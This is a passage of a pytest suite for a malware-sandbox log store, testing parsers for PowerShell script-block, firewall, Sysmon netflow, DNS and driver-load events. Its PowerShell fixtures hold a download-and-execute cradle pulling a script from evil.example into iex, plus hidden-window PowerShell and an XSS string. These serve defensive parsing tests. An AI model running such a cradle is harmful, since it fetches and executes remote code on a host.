"""Log store and source parsers (webui/log_store.py).

No wall clock, no local time zone and no VM: the readers are fakes, the firewall
offset is injected and every time is fixed.
"""

import json
import os
import threading
from datetime import datetime, timezone

import pytest

import log_store as ls

SAMPLES = os.path.join(os.path.dirname(__file__), "samples", "logs")
NOW = datetime(2026, 11, 14, 12, 0, 0, tzinfo=timezone.utc)


def sample(name):
    with open(os.path.join(SAMPLES, name), encoding="utf-8") as f:
        return f.read()


# ---- store -------------------------------------------------------------------------------


def test_add_assigns_monotonic_ids_and_counts():
    s = ls.LogStore()
    a = s.add("access", "2026-11-14T10:00:00Z", "GET /x", {"status": 200})
    b = s.add("dns", "2026-11-14T10:00:01Z", "evil.example", {})
    c = s.add("access", "2026-11-14T10:00:02Z", "GET /y", {})
    assert [a["id"], b["id"], c["id"]] == ["access-1", "dns-2", "access-3"]
    assert a["source"] == "access" and a["fields"] == {"status": 200}
    assert s.counts() == {"powershell": 0, "access": 2, "mcp": 0, "netflow": 0, "dns": 1, "firewall": 0,
                          "drivers": 0}
    assert s.last_time("access") == "2026-11-14T10:00:02Z"
    assert s.last_time("mcp") is None


def test_unknown_source_is_rejected():
    with pytest.raises(ValueError):
        ls.LogStore().add("syslog", "2026-11-14T10:00:00Z", "x", {})


def test_last_time_is_the_latest_not_the_last_added():
    s = ls.LogStore()
    s.add("dns", "2026-11-14T10:00:05Z", "a", {})
    s.add("dns", "2026-11-14T10:00:01Z", "b", {})
    s.add("dns", "2026-11-14T10:00:05.500Z", "c", {})
    assert s.last_time("dns") == "2026-11-14T10:00:05.500Z"


def test_each_source_has_its_own_ring():
    s = ls.LogStore(max_events=2)
    s.add("access", "2026-11-14T10:00:01Z", "a1", {})
    s.add("dns", "2026-11-14T10:00:02Z", "d1", {})
    s.add("access", "2026-11-14T10:00:03Z", "a2", {})
    s.add("mcp", "2026-11-14T10:00:04Z", "m1", {})
    s.add("access", "2026-11-14T10:00:05Z", "a3", {})
    assert [e["message"] for e in s.snapshot()] == ["d1", "a2", "m1", "a3"]      # only access lost its oldest
    assert s.counts()["access"] == 2 and s.counts()["dns"] == 1 and s.counts()["mcp"] == 1
    s.add("dns", "2026-11-14T10:00:06Z", "d2", {})
    s.add("dns", "2026-11-14T10:00:07Z", "d3", {})
    assert [e["message"] for e in s.snapshot()] == ["a2", "m1", "a3", "d2", "d3"]
    assert s.counts()["dns"] == 2 and s.last_time("dns") == "2026-11-14T10:00:07Z"


def test_drivers_is_a_known_source_with_a_cap():
    """``_insert`` refuses a source that is not in ``SOURCES``, and ``caps`` and the
    character budget are built from it: a source is both or it is nothing."""
    assert "drivers" in ls.SOURCES and ls.SOURCE_CAPS["drivers"] > 0
    s = ls.LogStore()
    assert s.add("drivers", "2026-11-14T10:00:00Z", "driver loaded: a.sys", {})["id"] == "drivers-1"
    assert s.counts()["drivers"] == 1 and s.budgets["drivers"] > 0


def test_source_caps_are_the_documented_ones_and_can_be_overridden():
    assert ls.SOURCE_CAPS == {"powershell": 15000, "firewall": 10000, "dns": 10000, "access": 10000,
                              "netflow": 5000, "mcp": 5000, "drivers": 5000}
    assert ls.MAX_CHARS == 50_000_000
    s = ls.LogStore(caps={"dns": 2})
    for i in range(5):
        s.add("dns", "2026-11-14T10:00:%02dZ" % i, f"d{i}", {})
        s.add("access", "2026-11-14T10:00:%02dZ" % i, f"a{i}", {})
    assert s.counts()["dns"] == 2 and s.counts()["access"] == 5


def test_a_firewall_burst_does_not_evict_powershell_events():
    s = ls.LogStore()
    ps = [s.add("powershell", "2026-11-14T10:00:00Z", f"script {i}", {"i": i}) for i in range(100)]
    for i in range(50000):
        s.add("firewall", "2026-11-14T10:00:01Z", f"ALLOW {i}", {})
    for i in range(20000):
        s.add("access", "2026-11-14T10:00:02Z", f"GET /{i}", {})
    snap = s.snapshot()
    assert [e["id"] for e in snap if e["source"] == "powershell"] == [e["id"] for e in ps]
    assert s.counts()["firewall"] == 10000 and s.counts()["access"] == 10000
    fw = [e["message"] for e in snap if e["source"] == "firewall"]
    assert fw[0] == "ALLOW 40000" and fw[-1] == "ALLOW 49999"


def test_netflow_ring_is_capped_and_replaced_flows_do_not_push_others_out():
    s = ls.LogStore(caps={"netflow": 3})
    s.add("powershell", "2026-11-14T10:00:00Z", "p", {})
    s.replace_netflows([{"time": "2026-11-14T10:00:%02dZ" % i, "message": f"f{i}", "fields": {"pid": i}}
                        for i in range(5)])
    assert [e["message"] for e in s.snapshot() if e["source"] == "netflow"] == ["f2", "f3", "f4"]
    assert s.counts()["powershell"] == 1


def test_snapshot_keeps_the_order_in_which_events_were_added():
    s = ls.LogStore()
    s.add("access", "2026-11-14T10:00:01Z", "a", {})
    s.add("dns", "2026-11-14T10:00:02Z", "d", {})
    s.add("access", "2026-11-14T10:00:03Z", "b", {})
    assert [e["message"] for e in s.snapshot()] == ["a", "d", "b"]


def test_get_returns_the_event_by_id_or_none():
    s = ls.LogStore(caps={"access": 1})
    a = s.add("access", "2026-11-14T10:00:01Z", "a", {})
    b = s.add("access", "2026-11-14T10:00:02Z", "b", {})
    assert s.get(b["id"]) == b and s.get(a["id"]) is None
    assert s.get("nope") is None and s.get("dns-999") is None and s.get("bogus-1") is None


def test_snapshot_is_a_copy():
    s = ls.LogStore()
    s.add("access", "2026-11-14T10:00:00Z", "a", {})
    snap = s.snapshot()
    snap.clear()
    s.add("access", "2026-11-14T10:00:01Z", "b", {})
    assert len(snap) == 0 and len(s.snapshot()) == 2


def test_extend_and_sources_status():
    s = ls.LogStore()
    s.extend([{"source": "dns", "time": "2026-11-14T10:00:00Z", "message": "m", "fields": {"query": "q"}}])
    s.set_status("firewall", "unavailable", "Firewall logging is off")
    rows = {r["source"]: r for r in s.sources()}
    assert list(rows) == list(ls.SOURCES)
    assert rows["dns"] == {"source": "dns", "count": 1, "last_time": "2026-11-14T10:00:00Z",
                           "status": "ok", "hint": ""}
    assert rows["firewall"]["status"] == "unavailable" and rows["firewall"]["hint"] == "Firewall logging is off"


def test_replace_netflows_only_touches_netflow():
    s = ls.LogStore()
    s.add("dns", "2026-11-14T10:00:00Z", "d", {})
    s.add("netflow", "2026-11-14T10:00:00Z", "old", {})
    s.replace_netflows([{"time": "2026-11-14T10:01:00Z", "message": "new", "fields": {"count": 2}}])
    assert [(e["source"], e["message"]) for e in s.snapshot()] == [("dns", "d"), ("netflow", "new")]
    assert s.counts()["netflow"] == 1 and s.last_time("netflow") == "2026-11-14T10:01:00Z"


def test_store_is_thread_safe():
    s = ls.LogStore(max_events=500)

    def work(n):
        for i in range(300):
            s.add("access", "2026-11-14T10:00:00Z", f"{n}-{i}", {})
            s.snapshot()

    threads = [threading.Thread(target=work, args=(n,)) for n in range(6)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    assert s.counts()["access"] == 500
    ids = [int(e["id"].split("-")[1]) for e in s.snapshot()]
    assert ids == sorted(ids) and len(set(ids)) == 500


# ---- persistence -------------------------------------------------------------------------


def test_only_access_and_mcp_are_persisted(tmp_path):
    s = ls.LogStore(persist_dir=str(tmp_path))
    s.add("access", "2026-11-14T10:00:00Z", "GET /x", {"status": 200})
    s.add("mcp", "2026-11-14T10:00:01Z", "scan", {"tool": "tdc_scan"})
    s.add("dns", "2026-11-14T10:00:02Z", "q", {})
    assert sorted(os.listdir(tmp_path)) == ["access.jsonl", "mcp.jsonl"]
    line = json.loads((tmp_path / "access.jsonl").read_text(encoding="utf-8"))
    assert line["message"] == "GET /x" and line["fields"] == {"status": 200}


def test_persisted_events_load_in_time_order_and_skip_broken_lines(tmp_path):
    (tmp_path / "access.jsonl.1").write_text(
        json.dumps({"time": "2026-11-14T09:00:00Z", "source": "access", "message": "old", "fields": {}}) + "\n",
        encoding="utf-8")
    (tmp_path / "access.jsonl").write_text(
        json.dumps({"time": "2026-11-14T10:00:00Z", "source": "access", "message": "new", "fields": {"a": 1}}) + "\n"
        + "{not json\n"
        + json.dumps(["not", "a", "dict"]) + "\n"
        + json.dumps({"time": 5, "message": "no time"}) + "\n"
        + "\n", encoding="utf-8")
    before = (tmp_path / "access.jsonl").read_text(encoding="utf-8")
    s = ls.LogStore(persist_dir=str(tmp_path))
    assert s.load_persisted() == 2
    assert (tmp_path / "access.jsonl").read_text(encoding="utf-8") == before     # loading writes nothing
    snap = s.snapshot()
    assert [e["message"] for e in snap] == ["old", "new"]
    assert snap[1]["fields"] == {"a": 1} and snap[1]["id"].startswith("access-")
    s.add("access", "2026-11-14T11:00:00Z", "later", {})
    assert (tmp_path / "access.jsonl").read_text(encoding="utf-8").endswith('"message": "later", "fields": {}}\n')


def test_persisted_file_rotates_at_10_mb_and_keeps_one_old_file(tmp_path, monkeypatch):
    monkeypatch.setattr(ls, "ROTATE_BYTES", 600)
    s = ls.LogStore(persist_dir=str(tmp_path))
    for i in range(40):
        s.add("access", f"2026-11-14T10:00:{i:02d}Z", f"GET /{i:04d}" + "x" * 40, {"i": i})
    names = sorted(os.listdir(tmp_path))
    assert names == ["access.jsonl", "access.jsonl.1"]
    assert (tmp_path / "access.jsonl").stat().st_size <= 600
    s2 = ls.LogStore(persist_dir=str(tmp_path))
    n = s2.load_persisted()
    msgs = [e["message"] for e in s2.snapshot()]
    assert 0 < n < 40 and msgs == sorted(msgs) and msgs[-1].startswith("GET /0039")


def test_rotation_limit_is_10_mb():
    assert ls.ROTATE_BYTES == 10 * 1024 * 1024


def test_persist_failure_does_not_break_add(tmp_path):
    blocker = tmp_path / "file"
    blocker.write_text("x")
    s = ls.LogStore(persist_dir=str(blocker / "sub"))
    assert s.add("access", "2026-11-14T10:00:00Z", "a", {})["id"] == "access-1"


# ---- PowerShell --------------------------------------------------------------------------


def test_script_block_in_three_unordered_parts_is_one_event():
    events = ls.parse_powershell_events(sample("ps_scriptblock_3parts.xml"))
    assert len(events) == 1
    e = events[0]
    assert e["source"] == "powershell"
    script = '$u = "http://evil.example/a.ps1"; $c = New-Object Net.WebClient; $c.DownloadString($u) | iex'
    assert e["message"] == script and "script" not in e["fields"]
    assert e["time"] == "2026-11-14T10:00:00.123Z"
    f = e["fields"]
    assert f["event_id"] == 4104 and f["record_id"] == 101 and f["pid"] == 4242 and f["user_sid"] == "S-1-5-18"
    assert f["script_block_id"] == "{11111111-2222-3333-4444-555555555555}"
    assert f["message_number"] == 1 and f["message_total"] == 3 and f["path"] == ""
    assert "partial" not in f


def test_script_block_with_a_missing_part_is_partial():
    events = ls.parse_powershell_events(sample("ps_scriptblock_partial.xml"))
    assert len(events) == 1
    assert events[0]["fields"]["partial"] is True
    assert events[0]["message"] == "part one part three"
    assert events[0]["fields"]["message_total"] == 3


def test_4103_payload_context_host_application_and_command():
    events = ls.parse_powershell_events(sample("ps_misc.xml"))
    e = next(x for x in events if x["fields"]["event_id"] == 4103)
    f = e["fields"]
    assert "value=\"http://evil.example/a.ps1\"" in f["payload"]
    assert f["context"].lstrip().startswith("Severity = Informational")
    assert f["host_application"].endswith("powershell.exe -nop -w hidden")
    assert f["command"] == "Invoke-WebRequest"
    assert f["record_id"] == 201 and e["message"].startswith("CommandInvocation(Invoke-WebRequest)")


def test_4100_error_text():
    e = next(x for x in ls.parse_powershell_events(sample("ps_misc.xml")) if x["fields"]["event_id"] == 4100)
    assert "Cannot find path" in e["fields"]["error"] and e["message"].startswith("Error Message")


def test_broken_event_is_skipped_and_the_rest_is_kept():
    events = ls.parse_powershell_events(sample("ps_misc.xml"))
    assert [e["fields"]["event_id"] for e in events] == [4103, 4100, 4104]
    assert [e["time"] for e in events] == sorted(e["time"] for e in events)


def test_script_text_stays_raw_html_and_ansi():
    e = ls.parse_powershell_events(sample("ps_misc.xml"))[-1]
    assert e["message"] == 'Write-Host "<script>alert(1)</script>" \x1b[31mred\x1b[0m'
    assert "script" not in e["fields"] and e["fields"]["path"] == "C:\\tools\\x.ps1"


def test_raw_escape_character_in_xml_text_survives():
    xml = ('<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><EventID>4104</EventID>'
           '<TimeCreated SystemTime="2026-11-14T10:00:00.0000000Z"/><EventRecordID>1</EventRecordID></System>'
           '<EventData><Data Name="MessageNumber">1</Data><Data Name="MessageTotal">1</Data>'
           '<Data Name="ScriptBlockText">a\x1b[1mb</Data><Data Name="ScriptBlockId">{x}</Data></EventData></Event>')
    assert ls.parse_powershell_events(xml)[0]["message"] == "a\x1b[1mb"


def test_empty_or_garbage_input_gives_no_events():
    assert ls.parse_powershell_events("") == []
    assert ls.parse_powershell_events("no xml at all") == []


# ---- firewall ----------------------------------------------------------------------------


def test_firewall_log_with_header_comments_and_a_broken_line():
    events = ls.parse_firewall_log(sample("firewall.log"), utc_offset_s=3600)
    assert [e["message"] for e in events] == [
        "ALLOW TCP 10.0.2.15:52311 -> 142.250.185.78:443",
        "DROP UDP 192.168.64.1:5353 -> 10.0.2.15:5353",
        "ALLOW ICMP 10.0.2.15 -> 8.8.8.8",
    ]
    first = events[0]
    assert first["source"] == "firewall"
    assert first["time"] == "2026-11-14T09:00:01Z"      # 10:00:01 local at UTC+1
    assert first["fields"] == {"action": "ALLOW", "protocol": "TCP", "src_ip": "10.0.2.15",
                               "dst_ip": "142.250.185.78", "src_port": 52311, "dst_port": 443, "size": 0,
                               "path": "SEND", "direction": "SEND", "pid": 4242}
    assert events[1]["fields"]["direction"] == "RECEIVE" and events[1]["fields"]["pid"] == 0
    assert "src_port" not in events[2]["fields"] and events[2]["fields"]["size"] == 60


def test_firewall_offset_is_applied_in_both_directions():
    line = "2026-11-14 01:30:00 ALLOW TCP 1.1.1.1 2.2.2.2 1 2 0 - - - - - - - SEND 7\n"
    assert ls.parse_firewall_log(line, utc_offset_s=-5 * 3600)[0]["time"] == "2026-11-14T06:30:00Z"
    assert ls.parse_firewall_log(line, utc_offset_s=3 * 3600)[0]["time"] == "2026-11-13T22:30:00Z"


def test_firewall_follows_the_fields_header_and_tolerates_a_missing_pid():
    text = ("#Fields: date time action protocol src-ip dst-ip src-port dst-port size path\n"
            "2026-11-14 10:00:01 ALLOW TCP 10.0.0.5 1.2.3.4 52311 443 0 SEND\n")
    e = ls.parse_firewall_log(text, utc_offset_s=0)[0]
    assert e["message"] == "ALLOW TCP 10.0.0.5:52311 -> 1.2.3.4:443" and "pid" not in e["fields"]
    assert e["fields"]["direction"] == "SEND"


def test_firewall_incremental_text_uses_the_given_columns():
    cols = ["date", "time", "action", "protocol", "src-ip", "dst-ip", "src-port", "dst-port", "size", "path"]
    text = "2026-11-14 10:00:01 DROP UDP 10.0.0.5 1.2.3.4 5000 53 0 SEND\n"
    assert ls.parse_firewall_log(text, 0, fields=cols)[0]["fields"]["dst_port"] == 53
    assert ls.firewall_fields("#Version: 1.5\n#Fields: date time action\n") == ["date", "time", "action"]
    assert ls.firewall_fields("nothing") is None


# ---- Sysmon ------------------------------------------------------------------------------


def conn(ts, image="C:\\x\\a.exe", pid="4242", dst="1.2.3.4", port="443", host="evil.example", proto="tcp",
         src="10.0.2.15"):
    ev = {"timestamp": ts, "event_id": 3, "pid": pid, "image": image, "user": "WIN11\\analyst",
          "type": "NetworkConnect", "dst_ip": dst, "dst_port": port, "dst_hostname": host, "protocol": proto}
    if src:
        ev["src_ip"] = src
    return ev


def test_netflows_are_bundled_and_counted():
    events = [
        conn("2026-11-14T11:00:01.100000+01:00"),
        conn("2026-11-14T11:00:05.200000+01:00"),
        conn("2026-11-14T11:00:03.000000+01:00"),
        conn("2026-11-14T11:00:04+01:00", port="80", host=""),
        conn("2026-11-14T11:00:04+01:00", pid="999"),
        {"timestamp": "2026-11-14T11:00:00+01:00", "event_id": 1, "image": "x"},
        {"error": "Sysmon not found"},
    ]
    flows = ls.netflows_from_sysmon(events)
    assert len(flows) == 3
    big = next(f for f in flows if f["fields"]["count"] == 3)
    assert big["source"] == "netflow"
    assert big["fields"] == {"image": "C:\\x\\a.exe", "pid": 4242, "protocol": "tcp", "src_ip": "10.0.2.15",
                             "dst_ip": "1.2.3.4", "dst_port": 443, "dst_hostname": "evil.example", "count": 3,
                             "first_seen": "2026-11-14T10:00:01Z", "last_seen": "2026-11-14T10:00:05Z"}
    assert big["time"] == "2026-11-14T10:00:05Z"
    assert big["message"] == "C:\\x\\a.exe \u2192 evil.example:443 (3\u00d7)"
    nohost = next(f for f in flows if f["fields"]["dst_port"] == 80)
    assert nohost["message"] == "C:\\x\\a.exe \u2192 1.2.3.4:80 (1\u00d7)"
    assert [f["time"] for f in flows] == sorted(f["time"] for f in flows)


def test_netflow_key_ignores_source_port_but_not_src_ip():
    a = conn("2026-11-14T11:00:01+01:00")
    b = dict(conn("2026-11-14T11:00:02+01:00"), src_port="50000")
    c = conn("2026-11-14T11:00:03+01:00", src="192.168.0.9")
    flows = ls.netflows_from_sysmon([a, b, c])
    assert sorted(f["fields"]["count"] for f in flows) == [1, 2]


def test_netflow_ignores_sysmon_dash_placeholders():
    flows = ls.netflows_from_sysmon([
        conn("2026-11-14T11:00:01+01:00", image="C:\\Windows\\System32\\cmd.exe", dst="192.168.64.1",
             port="8766", host="-"),
        conn("2026-11-14T11:00:02+01:00", image="C:\\Windows\\System32\\cmd.exe", dst="192.168.64.1",
             port="8766", host="  "),
        conn("2026-11-14T11:00:03+01:00", image="-", dst="-", port="53", host="-", src="-"),
    ])
    cmd = next(f for f in flows if f["fields"]["dst_port"] == 8766)
    assert cmd["fields"]["dst_hostname"] is None and cmd["fields"]["dst_ip"] == "192.168.64.1"
    assert cmd["fields"]["count"] == 2
    assert cmd["message"] == "C:\\Windows\\System32\\cmd.exe \u2192 192.168.64.1:8766 (2\u00d7)"
    blank = next(f for f in flows if f["fields"]["dst_port"] == 53)
    assert blank["fields"]["image"] == "" and blank["fields"]["src_ip"] == "" and blank["fields"]["dst_ip"] == ""
    assert blank["fields"]["dst_hostname"] is None
    assert "-" not in blank["message"]


def test_dns_ignores_sysmon_dash_placeholders():
    dns = ls.dns_from_sysmon([{"timestamp": "2026-11-14T11:00:01+01:00", "event_id": 22, "pid": "7",
                               "image": "-", "query": "nx.example", "result": "-"}])
    assert dns[0]["message"] == "nx.example" and dns[0]["fields"]["image"] == ""
    assert dns[0]["fields"]["result"] == ""


def test_dns_events_from_sysmon():
    events = [
        {"timestamp": "2026-11-14T11:00:02+01:00", "event_id": 22, "pid": "4242", "image": "C:\\x\\a.exe",
         "type": "DNSQuery", "query": "evil.example", "result": "type: 5 c.evil.example;1.2.3.4;"},
        {"timestamp": "2026-11-14T11:00:01+01:00", "event_id": 22, "pid": "7", "image": "C:\\y.exe",
         "query": "nx.example", "result": "", "status": "NXDOMAIN"},
        conn("2026-11-14T11:00:00+01:00"),
    ]
    dns = ls.dns_from_sysmon(events)
    assert [d["fields"]["query"] for d in dns] == ["nx.example", "evil.example"]
    assert dns[1]["time"] == "2026-11-14T10:00:02Z" and dns[1]["source"] == "dns"
    assert dns[1]["fields"] == {"query": "evil.example", "result": "type: 5 c.evil.example;1.2.3.4;",
                                "image": "C:\\x\\a.exe", "pid": 4242, "status": None}
    assert dns[0]["fields"]["status"] == "NXDOMAIN" and dns[0]["message"] == "nx.example"
    assert dns[1]["message"] == "evil.example -> type: 5 c.evil.example;1.2.3.4;"


# ---- Sysmon driver loads (EID 6) ---------------------------------------------------------

VULN = r"C:\Windows\System32\drivers\vuln.sys"
HASHES = "SHA1=AB,MD5=CD,SHA256=" + "AA" * 32 + ",IMPHASH=EF"


def load(ts="2026-11-14T11:00:01+01:00", path=VULN, **data):
    """One EID 6 as ``_read_sysmon_events`` answers it: no ``ProcessId``, and the fields
    of an event type the reader does not promote under ``raw``."""
    raw = {"RuleName": "-", "ImageLoaded": path, "Hashes": HASHES, "Signed": "true",
           "Signature": "Example Driver Publisher", "SignatureStatus": "Valid"}
    raw.update(data)
    return {"timestamp": ts, "event_id": 6, "pid": None, "image": "", "user": "",
            "type": "Event_6", "raw": raw}


def test_driver_loads_from_sysmon_carry_the_image_the_hash_and_the_signature():
    (event,) = ls.drivers_from_sysmon([load(), conn("2026-11-14T11:00:02+01:00"),
                                       {"error": "Sysmon not found"}])
    assert event["source"] == "drivers" and event["time"] == "2026-11-14T10:00:01Z"
    assert event["fields"] == {"finding": "driver_load", "image_loaded": VULN, "name": "vuln.sys",
                               "sha256": "aa" * 32, "signer": "Example Driver Publisher",
                               "signed": True, "signature_status": "Valid"}
    assert event["message"] == ("driver loaded: " + VULN
                                + ", signed by Example Driver Publisher (Valid)")


def test_the_sha256_of_a_driver_load_is_lower_case_as_a_records_is():
    """Sysmon writes the digest in upper case and a record's is a hexdigest: one search
    for `sha256=<hex>` has to find the load and the finding about the same file."""
    assert ls.drivers_from_sysmon([load()])[0]["fields"]["sha256"] == "aa" * 32


def test_an_event_6_without_a_process_id_is_still_stored():
    """EID 6 carries no ProcessId - that must not discard the event. A driver load
    nobody can attribute to a process is still the strongest thing in this log."""
    ev = ls.drivers_from_sysmon([{"event_id": 6, "timestamp": "2026-11-14T11:00:01+01:00",
                                  "ImageLoaded": r"C:\x.sys", "Hashes": "SHA256=AA"}])
    assert len(ev) == 1 and "pid" not in ev[0]["fields"]
    assert ev[0]["fields"]["image_loaded"] == r"C:\x.sys" and ev[0]["message"].endswith("x.sys")


def test_a_driver_load_that_names_a_process_carries_its_pid():
    """Nothing attributes a load to a sample here; where Sysmon itself named a process,
    the event says which."""
    assert ls.drivers_from_sysmon([dict(load(), pid="4242")])[0]["fields"]["pid"] == 4242


def test_an_unsigned_driver_load_says_so_and_sysmon_placeholders_are_not_values():
    (event,) = ls.drivers_from_sysmon([load(Signed="false", Signature="-", SignatureStatus="-",
                                           Hashes="-")])
    assert event["fields"]["signed"] is False
    assert event["fields"]["signer"] is None and event["fields"]["signature_status"] is None
    assert event["fields"]["sha256"] is None
    assert event["message"] == "driver loaded: " + VULN + ", not signed"


def test_a_driver_load_whose_time_cannot_be_read_is_skipped():
    """As a connection and a query without a time are: the search filters by time, so an
    event with none would sit in the ring where no search can find it."""
    assert ls.drivers_from_sysmon([load(ts=""), load(ts="not a time")]) == []


def test_no_field_of_a_driver_load_is_one_the_search_resolves_itself():   # Ruling 18
    """log_search reads `id`, `time`, `source` and `message` (and `sourcetype`, `index`,
    `_time`, `_raw`) off the event before it looks in `fields`: a field of one of those
    names is in every row and reachable by no query."""
    import log_search                      # noqa: WPS433 - after conftest set sys.path
    (event,) = ls.drivers_from_sysmon([dict(load(), pid="4242")])
    shadowed = set(event["fields"]) & set(log_search._TOP_LEVEL)
    assert not shadowed, shadowed


# ---- collector ---------------------------------------------------------------------------


class Readers:
    def __init__(self):
        self.ps_calls, self.sysmon_calls, self.fw_calls = [], [], []
        self.ps_xml = sample("ps_misc.xml")
        self.sysmon = []
        self.fw_text = sample("firewall.log")
        self.fw_hint = ""
        self.fail = set()

    def powershell(self, since):
        self.ps_calls.append(since)
        if "ps" in self.fail:
            raise OSError("wevtutil: access denied\nsecond line")
        xml, self.ps_xml = self.ps_xml, ""
        return xml, 203

    def sysmon_read(self, ids, since):
        self.sysmon_calls.append((tuple(ids), since))
        if "sysmon" in self.fail:
            raise RuntimeError("Sysmon is not installed")
        return list(self.sysmon)

    def firewall(self, offset):
        self.fw_calls.append(offset)
        if "fw" in self.fail:
            raise PermissionError("pfirewall.log: denied")
        text, self.fw_text = self.fw_text, ""
        return text, 999, self.fw_hint


def make_collector(readers, store=None, now=NOW):
    store = store or ls.LogStore()
    return store, ls.Collector(store, readers.powershell, readers.sysmon_read, readers.firewall,
                               lambda: now, utc_offset_s=3600)


def test_collector_reads_every_source_incrementally():
    r = Readers()
    r.sysmon = [conn("2026-11-14T11:00:01+01:00"), conn("2026-11-14T11:00:02+01:00"),
                {"timestamp": "2026-11-14T11:00:03+01:00", "event_id": 22, "pid": "4242", "image": "a.exe",
                 "query": "evil.example", "result": "1.2.3.4"}]
    store, c = make_collector(r)
    added = c.tick()
    assert added == {"powershell": 3, "netflow": 1, "dns": 1, "drivers": 0, "firewall": 3}
    assert r.ps_calls == [None] and r.fw_calls == [None]
    assert r.sysmon_calls[0][0] == (3, 6, 22) and r.sysmon_calls[0][1] == "2026-11-13T12:00:00Z"
    counts = store.counts()
    assert counts["powershell"] == 3 and counts["netflow"] == 1 and counts["dns"] == 1 and counts["firewall"] == 3
    assert all(s["status"] == "ok" for s in store.sources())
    c.tick()
    assert r.ps_calls == [None, 203] and r.fw_calls == [None, 999]
    assert store.counts() == counts


def test_netflow_window_is_rebundled_not_double_counted():
    r = Readers()
    r.sysmon = [conn("2026-11-14T11:00:01+01:00"), conn("2026-11-14T11:00:02+01:00")]
    store, c = make_collector(r)
    c.tick()
    # the reader returns the overlap again plus one new connection
    r.sysmon = [conn("2026-11-14T11:00:02+01:00"), conn("2026-11-14T11:00:09+01:00")]
    c.tick()
    flows = [e for e in store.snapshot() if e["source"] == "netflow"]
    assert len(flows) == 1 and flows[0]["fields"]["count"] == 3
    assert flows[0]["fields"]["last_seen"] == "2026-11-14T10:00:09Z"
    assert r.sysmon_calls[1][1] == "2026-11-14T09:59:57Z"      # newest event of the first read minus the overlap


def _dns(epoch_offset_s, i):
    ms = int(round(epoch_offset_s * 1000))
    return {"timestamp": "2026-11-14T12:00:%02d.%03d+01:00" % (ms // 1000, ms % 1000) if ms < 60000 else "",
            "event_id": 22, "pid": "1", "image": "a.exe", "query": f"h{i}.example", "result": "1.2.3.4"}


class PagedSysmon:
    """A Sysmon reader like the real one: oldest first, at most ``page`` events, ``since`` at second resolution."""

    def __init__(self, events, page):
        self.events, self.page, self.calls = events, page, []

    def __call__(self, ids, since):
        self.calls.append(since)
        floor = ls._sysmon_epoch(since)
        due = [e for e in self.events if ls._sysmon_epoch(e["timestamp"]) >= floor]
        due.sort(key=lambda e: ls._sysmon_epoch(e["timestamp"]))
        return due[:self.page]


def test_a_sysmon_backlog_over_one_page_drains_over_the_ticks(monkeypatch):
    monkeypatch.setattr(ls, "SYSMON_PAGE", 100)
    r = Readers()
    r.sysmon = [_dns(i * 0.1, i) for i in range(150)]               # 15 s of events, 100 per page
    sysmon = PagedSysmon(r.sysmon, 100)
    store = ls.LogStore()
    c = ls.Collector(store, r.powershell, sysmon, r.firewall, lambda: NOW, utc_offset_s=3600)
    for _ in range(4):
        c.tick()
    assert store.counts()["dns"] == 150
    assert c._sysmon_since == pytest.approx(ls._sysmon_epoch(r.sysmon[-1]["timestamp"]) - ls.SYSMON_OVERLAP_S)


def test_a_full_page_inside_the_overlap_still_moves_the_position_on(monkeypatch):
    monkeypatch.setattr(ls, "SYSMON_PAGE", 100)
    r = Readers()
    r.sysmon = [_dns(i * 0.03, i) for i in range(150)]              # the first page spans less than the overlap
    sysmon = PagedSysmon(r.sysmon, 100)
    store = ls.LogStore()
    c = ls.Collector(store, r.powershell, sysmon, r.firewall, lambda: NOW, utc_offset_s=3600)
    for _ in range(4):
        c.tick()
    assert store.counts()["dns"] == 150


def test_a_future_sysmon_timestamp_does_not_stall_the_position():
    r = Readers()
    r.sysmon = [conn("2026-11-14T15:00:00+01:00")]                  # 14:00Z, two hours after NOW
    store, c = make_collector(r)
    c.tick()
    assert c._sysmon_since == NOW.timestamp() - ls.SYSMON_OVERLAP_S
    c.tick()
    assert r.sysmon_calls[1][1] == "2026-11-14T11:59:55Z"


def test_dns_events_are_not_added_twice():
    r = Readers()
    q = {"timestamp": "2026-11-14T11:00:03+01:00", "event_id": 22, "pid": "1", "image": "a.exe",
         "query": "evil.example", "result": "1.2.3.4"}
    r.sysmon = [q]
    store, c = make_collector(r)
    c.tick()
    c.tick()
    assert store.counts()["dns"] == 1


def test_the_collector_asks_sysmon_for_event_6():
    """The behavioural event of the DRIVERS tab: without 6 in the read, a sample that
    loaded a driver leaves no trace in the LOGS tab at all."""
    r = Readers()
    r.ps_xml = ""
    store, c = make_collector(r)
    c.tick()
    assert 6 in r.sysmon_calls[0][0]


def test_driver_load_events_come_from_sysmon_event_6():
    r = Readers()
    r.ps_xml = ""
    r.sysmon = [load()]
    store, c = make_collector(r)
    assert c.tick()["drivers"] == 1
    (event,) = [e for e in store.snapshot() if e["source"] == "drivers"]
    assert event["fields"]["image_loaded"].endswith(".sys")
    assert event["time"] == "2026-11-14T10:00:01Z"


def test_driver_loads_are_not_added_twice():
    """The read overlaps by SYSMON_OVERLAP_S, so the same load comes back next tick."""
    r = Readers()
    r.ps_xml = ""
    r.sysmon = [load()]
    store, c = make_collector(r)
    c.tick()
    c.tick()
    assert store.counts()["drivers"] == 1


def test_the_driver_loads_seen_cache_is_capped(monkeypatch):
    monkeypatch.setattr(ls, "DRIVERS_SEEN_LIMIT", 3)
    r = Readers()
    r.ps_xml = ""
    r.sysmon = [load(ts="2026-11-14T11:00:%02d+01:00" % i, path=r"C:\d%d.sys" % i) for i in range(10)]
    store, c = make_collector(r)
    c.tick()
    assert len(c._loads_seen) == 3
    assert store.counts()["drivers"] == 10


def test_start_read_is_limited_to_24_hours():
    r = Readers()
    r.ps_xml = ""
    r.fw_text = ("2026-11-12 10:00:00 ALLOW TCP 1.1.1.1 2.2.2.2 1 2 0 - - - - - - - SEND 7\n"
                 "2026-11-14 10:00:00 ALLOW TCP 1.1.1.1 2.2.2.2 1 2 0 - - - - - - - SEND 7\n")
    r.sysmon = [conn("2026-11-12T11:00:00+01:00"), conn("2026-11-14T11:00:00+01:00", port="80")]
    store, c = make_collector(r)
    c.tick()
    assert store.counts()["firewall"] == 1
    assert [f["fields"]["dst_port"] for f in store.snapshot() if f["source"] == "netflow"] == [80]


def test_start_read_keeps_at_most_5000_per_source(monkeypatch):
    monkeypatch.setattr(ls, "START_LIMIT", 4)
    r = Readers()
    r.ps_xml = ""
    r.fw_text = "".join(f"2026-11-14 10:00:{i:02d} ALLOW TCP 1.1.1.1 2.2.2.2 1 2 0 - - - - - - - SEND 7\n"
